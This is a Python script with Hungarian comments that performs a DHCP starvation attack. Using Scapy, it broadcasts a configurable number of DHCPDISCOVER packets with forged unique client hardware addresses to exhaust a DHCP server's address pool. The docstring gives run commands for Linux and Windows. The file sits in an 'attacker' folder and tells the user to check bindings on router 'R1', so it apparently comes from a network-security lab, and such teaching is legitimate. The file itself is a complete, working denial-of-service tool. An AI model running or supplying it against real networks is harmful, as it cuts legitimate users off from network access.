#!/usr/bin/env python3
r"""Kimeríti a DHCP-poolt egyedi ügyfél-MAC-okkal küldött DISCOVER-ekkel.

Futtatás (Linux/macOS): sudo python dhcp_starve.py eth0 250
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\dhcp_starve.py "Ethernet" 250
"""
import random, struct, sys
from scapy.all import Ether, IP, UDP, BOOTP, DHCP, sendp, conf

from _common import pick_iface, mac_of, ensure_utf8_stdout, ensure_privileges


def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    n = int(sys.argv[2]) if len(sys.argv) > 2 else 250
    conf.iface = iface
    real_mac = mac_of(iface)
    print(f"[*] {n} DHCPDISCOVER különböző ügyfél-MAC-okkal a(z) {iface}-n...")
    for i in range(n):
        chaddr = (bytes.fromhex(real_mac.replace(":", "")) +
                  struct.pack(">IH", i, 0)).ljust(16, b"\x00")[:16]
        sendp(Ether(dst="ff:ff:ff:ff:ff:ff", src=real_mac) /
              IP(src="0.0.0.0", dst="255.255.255.255") / UDP(sport=68, dport=67) /
              BOOTP(chaddr=chaddr, xid=random.randint(1, 2**32 - 1), flags=0x8000) /
              DHCP(options=[("message-type", "discover"),
                            ("param_req_list", [1, 3, 6, 15, 51]), "end"]),
              verbose=0)
        if (i + 1) % 25 == 0:
            print(f"[+] {i + 1} DISCOVER elküldve")
    print("[!] Kész. Nézd: 'show ip dhcp binding' az R1-en.")


if __name__ == "__main__":
    main()
